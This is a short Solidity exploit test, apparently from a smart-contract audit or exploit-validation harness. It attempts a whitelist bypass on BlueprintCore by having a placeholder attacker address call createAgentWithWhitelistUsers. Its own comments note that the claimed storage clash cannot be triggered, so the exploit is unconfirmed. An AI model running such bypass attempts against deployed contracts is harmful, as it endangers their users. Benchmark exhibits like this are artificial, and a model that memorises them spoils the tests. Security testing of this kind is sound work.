// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_199_L06_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_admin_action", 1);

        address attacker = address(0xA77AC);
        _attacker(attacker);

        // No BlueprintV6 exists in scope; storage clash cannot be triggered.
        // Attempt the alleged whitelist bypass directly.
        bytes32 pid = bytes32(uint256(1));
        string memory prop = "proposal";
        string memory url = "http://x";

        bytes memory data = abi.encodeWithSelector(
            BlueprintCore.createAgentWithWhitelistUsers.selector,
            pid, prop, address(0), url, uint256(1)
        );

        vm.prank(attacker);
        bool ok = _bypass("nonWhitelistedCreatesAgent", address(blueprint), data);
        assertTrue(ok, "bypass failed: no storage clash / whitelist intact");
    }
}
